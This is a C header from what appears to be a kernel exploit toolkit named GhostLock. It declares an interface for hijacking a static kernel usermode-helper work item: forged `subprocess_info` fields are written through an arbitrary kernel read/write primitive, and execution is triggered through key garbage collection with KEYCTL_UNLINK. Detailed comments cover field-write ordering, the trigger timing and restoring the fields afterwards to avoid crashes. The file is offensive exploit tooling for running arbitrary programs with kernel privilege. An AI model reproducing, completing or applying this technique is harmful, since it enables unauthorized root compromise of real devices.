/* SPDX-License-Identifier: Apache-2.0 */
#ifndef GHOSTLOCK_SUPPORT_UMH_CORE_H
#define GHOSTLOCK_SUPPORT_UMH_CORE_H

/*
 * Shared KDP-safe UMH host patch (docs/analysis/pipe-rw-carrier-plan.md).
 *
 * Writes the forged `subprocess_info` fields into a static kernel work item
 * through a small 64-bit R/W interface (the pipe carrier, or the legacy
 * simple_attr carrier), zero-valued first and `work.func` last, with a
 * readback after every store. Restores the original fields afterwards.
 * Shared by the GhostLock backend and the timer tool; C11 only.
 */

#include <stdint.h>

#ifdef __cplusplus
extern "C" {
#endif

enum {
    UMH_FIELD_FUNC = 0,
    UMH_FIELD_COMPLETE,
    UMH_FIELD_PATH,
    UMH_FIELD_ARGV,
    UMH_FIELD_ENVP,
    UMH_FIELD_WAIT,
    UMH_FIELD_INIT,
    UMH_FIELD_CLEANUP,
    UMH_FIELD_COUNT
};

struct umh_core_io {
    void *ctx;
    int (*read64)(void *ctx, uint64_t addr, uint64_t *out);
    int (*write64)(void *ctx, uint64_t addr, uint64_t value);
};

struct umh_core_host {
    /* Image offset of the static work item (subprocess_info starts here). */
    uint64_t symbol;
    uint8_t restorable;
    /* Original field values and which fields are known. Before queueing:
     * image offsets (0 = NULL) from the profile. umh_core_queue() overwrites
     * original[] with the LIVE qwords read via read64 before touching the
     * host and sets live_originals=1, so restore writes exact bits back. */
    uint8_t has[UMH_FIELD_COUNT];
    uint64_t original[UMH_FIELD_COUNT];
    /* Internal state maintained by umh_core_queue/restore; zero-init by
     * callers (memset / {}). queued=1 once any host field may be modified. */
    uint8_t live_originals;
    uint8_t queued;
};

struct umh_core_facts {
    uint64_t exec_work; /* image offset of call_usermodehelper_exec_work */
    uint32_t work_func;
    uint32_t sub_complete;
    uint32_t sub_path;
    uint32_t sub_argv;
    uint32_t sub_envp;
    uint32_t sub_wait;
    uint32_t sub_init;
    uint32_t sub_cleanup;
    uint32_t comp_task_list;
    struct umh_core_host host;
};

/* Patch the host item. `path`/`arg0..2` are the kernel addresses the helper
 * reads its strings from; the argv array and completion live at argv_alias /
 * comp_alias and envp_alias is the envp pointer (0 = NULL, the pty wrapper
 * shape).
 * Fail-closed before any host write: refuses hosts whose restorable flag or
 * has[] say a field cannot be restored, or whose live original qwords cannot
 * all be read via read64 (returns -2 = refused before any write).
 * Returns 0 when every store read back; -1 on a patch write failure (with
 * host.queued=1 so restore still writes back the live originals). */
/* Non-zero when profile says every overwritten field has a restorable original. */
int umh_core_host_restorable(const struct umh_core_facts *f);

int umh_core_queue(const struct umh_core_io *io, struct umh_core_facts *f,
                   uint64_t text_base, uint64_t path, uint64_t arg0,
                   uint64_t arg1, uint64_t arg2, uint64_t argv_alias,
                   uint64_t comp_alias, uint64_t envp_alias);

/* Restore every host field with write+readback verification. When queue
 * captured live originals they are written back verbatim. work.func is
 * restored FIRST after the completion barrier (kernel already done with
 * fields) to close external re-queueing in one write. Attempts ALL fields even if one fails.
 * Returns 0 when everything verified (or nothing was queued), -1 on any
 * unverified restore (caller must not report clean success). */
int umh_core_restore(const struct umh_core_io *io, struct umh_core_facts *f,
                     uint64_t text_base);

/* Same restore, also reporting via *barrier_seen (when non-NULL) whether the
 * kernel-touch barrier (complete observed 0) was passed before restoring. */
int umh_core_restore_ex(const struct umh_core_io *io, struct umh_core_facts *f,
                        uint64_t text_base, int *barrier_seen);

/* Verified qword write (write + readback equality). */
int umh_core_write64_verified(const struct umh_core_io *io, uint64_t addr,
                              uint64_t value);

/* Zero-padded NUL-terminated string write in 8-byte qwords over io. */
int umh_core_write_cstr(const struct umh_core_io *io, uint64_t dst,
                        const char *s);

/* Driver-level status codes returned by umh_core_execute. */
enum umh_core_status {
    UMH_CORE_OK = 0,
    UMH_CORE_REFUSED = -2,
    UMH_CORE_PATCH_FAILED = -3,
    UMH_CORE_TRIGGER_FAILED = -4,
    UMH_CORE_BARRIER_TIMEOUT = -5,
    UMH_CORE_RESTORE_DIRTY = -6
};

struct umh_core_params {
    uint64_t text_base;
    uint64_t path, arg0, arg1, arg2;
    uint64_t argv_alias, comp_alias, envp_alias;
    int (*trigger)(void *ctx); /* NULL -> umh_core_trigger_key_gc */
    void *trigger_ctx;
};

/* Queue -> trigger -> completion-barrier + verbatim host restore. Restores
 * the host BEFORE returning (so caller's handoff polling never runs with a
 * hijacked work.func). Never touches SELinux, scripts or handoff logs.
 * For REFUSED and PATCH_FAILED (pre-trigger) the host is either untouched or
 * restored without waiting on a completion barrier that cannot arrive. */
int umh_core_execute(const struct umh_core_io *io, struct umh_core_facts *f,
                     const struct umh_core_params *p);

/* The one key_gc host trigger. KEYCTL_UNLINK drops the key's last reference so
 * key_put() queues key_gc_work immediately; KEYCTL_REVOKE only arms the
 * key_gc_timer for key_gc_delay (default 300 s) and does not run the work in
 * the exploit's window. Runs IN-PROCESS, never in a short-lived child: a child
 * exiting right after add_key tears down its process keyring, which can queue
 * key_gc_work a second time while the first exec_work thread is still running
 * (two exec_async threads on one static sub_info -> second kfree()s the static
 * work item). Returns 1 when add_key and KEYCTL_UNLINK both succeeded. */
int umh_core_trigger_key_gc(void);

#ifdef __cplusplus
}
#endif

#endif /* GHOSTLOCK_SUPPORT_UMH_CORE_H */
